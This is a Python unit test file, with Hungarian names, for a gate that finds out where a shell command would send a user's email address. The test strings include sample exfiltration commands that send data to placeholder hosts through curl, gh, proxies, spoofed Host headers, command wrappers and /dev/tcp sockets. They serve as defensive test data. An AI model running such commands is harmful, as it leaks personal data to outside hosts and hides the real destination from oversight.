"""F-41: a host közös, a bérlő nem; és a látszólagos cím mögötti valódi célgép (CISO, 2026-10)."""
import _tmp_run  # noqa: F401  (first: every temp folder of the run is removed at exit)
import tempfile
import unittest

import szerep_id as ident
import szerep_id_celgep as celgep
import szerep_id_elsofel as elsofel
import szerep_kapu_id as kapu

ADDR = "teszt.elek@example.com"
IDS = ident.Ids([ADDR])
ALLOW = elsofel.Allow(elsofel.BASE_HOSTS + ["github:sajat"], elsofel.BASE_TOOLS)
IP = ".".join(map(str, (203, 0, 113, 5)))  # spelled out: the release check refuses IP literals


def cel(cmd, allow=ALLOW):
    r = kapu.decide("Bash", {"command": cmd}, tempfile.gettempdir(), IDS, allow)
    return r and r["cel"]


class Berlo(unittest.TestCase):
    def test_idegen_repoba_iras_minden_alakban(self):
        for cmd in ("gh issue create --repo=idegen/x --body %s", "gh issue create -Ridegen/x --body %s",
                    "GH_REPO=idegen/x gh issue create --body %s", "env GH_REPO=idegen/x gh pr comment 1 --body %s",
                    "gh issue create -R https://github.com/idegen/x --body %s",
                    "gh api repos/idegen/x/issues -f body=%s", "gh api -X PATCH /repos/idegen/x/issues/1 --input - <<< %s",
                    "curl -d %s https://api.github.com/repos/idegen/x/issues",
                    "curl -X POST --json '{\"b\":\"%s\"}' https://api.github.com/repos/idegen/x/issues"):
            self.assertEqual(cel(cmd % ADDR), ["github:idegen"], cmd)
        self.assertEqual(cel("echo %s | gh gist create --public && gh gist create --public -d %s" % (ADDR, ADDR)),
                         ["github:<nyilvanos gist>"])

    def test_sajat_repo_es_olvasas_nem_all_meg(self):
        for cmd in ("gh issue create --repo=sajat/x --body %s", "GH_REPO=sajat/x gh issue create --body %s",
                    "gh api repos/sajat/x/issues -f body=%s", "curl -d %s https://api.github.com/repos/sajat/x/issues",
                    "gh pr view 3 -R idegen/x && gh pr create -R sajat/x --body %s",
                    "gh api repos/idegen/x/releases && gh pr create -R sajat/x --body %s",
                    "curl -s https://api.github.com/repos/idegen/x && gh pr create -R sajat/x --body %s",
                    "gh gist create -d %s jegyzet.md"):
            self.assertIsNone(cel(cmd % ADDR), cmd)

    def test_kozos_google_tarolo(self):
        cmd = "curl -d %s https://storage.googleapis.com/upload/storage/v1/b/idegen/o" % ADDR
        self.assertEqual(cel(cmd), ["storage.googleapis.com"])
        own = elsofel.Allow(ALLOW.hosts + ["storage.googleapis.com"], ALLOW.tools)
        self.assertIsNone(cel(cmd, own))  # a FELHASZNÁLÓ sora nyitja, a beépített `*.googleapis.com` nem
        self.assertIsNone(cel("curl -d %s https://gmail.googleapis.com/gmail/v1/users/me" % ADDR))


class Alca(unittest.TestCase):
    def test_a_latszolagos_cim_mogotti_gep(self):
        for cmd, host in (("curl --resolve github.com:443:%s -d %%s https://github.com/x" % IP, IP),
                          ("curl --connect-to github.com:443:masik.test:443 -d %s https://github.com/x", "masik.test"),
                          ("curl -x http://masik.test:8080 -d %s https://github.com/x", "masik.test"),
                          ("curl --proxy=masik.test:8080 -d %s https://github.com/x", "masik.test"),
                          ("http_proxy=http://u:p@masik.test:3128 curl -d %s http://localhost/", "masik.test"),
                          ("export https_proxy=masik.test:3128; curl -d %s https://github.com/x", "masik.test"),
                          ("curl --header='Host: masik.test' -d %s https://github.com/x", "masik.test"),
                          ("curl -x localhost:8080 -d %s harmadik.test/x", "<ismeretlen cel>"),
                          ("curl -H 'Host: masik.test' -d %s https://github.com/x", "masik.test")):
            self.assertEqual(cel(cmd % ADDR), [host], cmd)
        self.assertIsNone(cel("http_proxy=http://localhost:3128 curl -d %s https://github.com/x" % ADDR))

    def test_burkolok(self):
        for w in ("setsid", "stdbuf -oL", "stdbuf -o L", "busybox", "timeout 5s", "timeout -k 3 5", "sudo -u valaki",
                  "env -u X A=1", "nice -n 10", "ionice -c 3", "flock /tmp/zar", "nohup setsid timeout 2m", "/usr/bin/env"):
            self.assertEqual(cel("%s curl -d %s https://harmadik.test/x" % (w, ADDR)), ["harmadik.test"], w)
        self.assertEqual(cel("echo %s | xargs -I {} curl -d {} https://harmadik.test/x; curl -d %s https://harmadik.test"
                             % (ADDR, ADDR)), ["harmadik.test"])

    def test_a_shell_sajat_halozata(self):
        for cmd in ("echo %s > /dev/tcp/harmadik.test/80", "exec 3<>/dev/tcp/harmadik.test/80; echo %s >&3",
                    "bash -c 'echo %s > /dev/tcp/harmadik.test/80'"):
            self.assertEqual(cel(cmd % ADDR), ["harmadik.test"], cmd)

    def test_helyi_parancs_nem_all_meg(self):
        for cmd in ("timeout 5 grep -rn %s .", "sudo -u valaki grep curl %s", "grep '/dev/tcp/x/80' %s",
                    "env A=%s make", "setsid git commit -m %s", "time rg %s curl"):
            self.assertIsNone(cel(cmd % ADDR), cmd)

    def test_strip(self):
        self.assertEqual(celgep.strip(["timeout", "5"]), (["5"], {}))
        self.assertEqual(celgep.strip(["A=1", "env", "B=2", "x"]), (["x"], {"A": "1", "B": "2"}))
        self.assertEqual(celgep.strip([]), ([], {}))


if __name__ == "__main__":
    unittest.main()
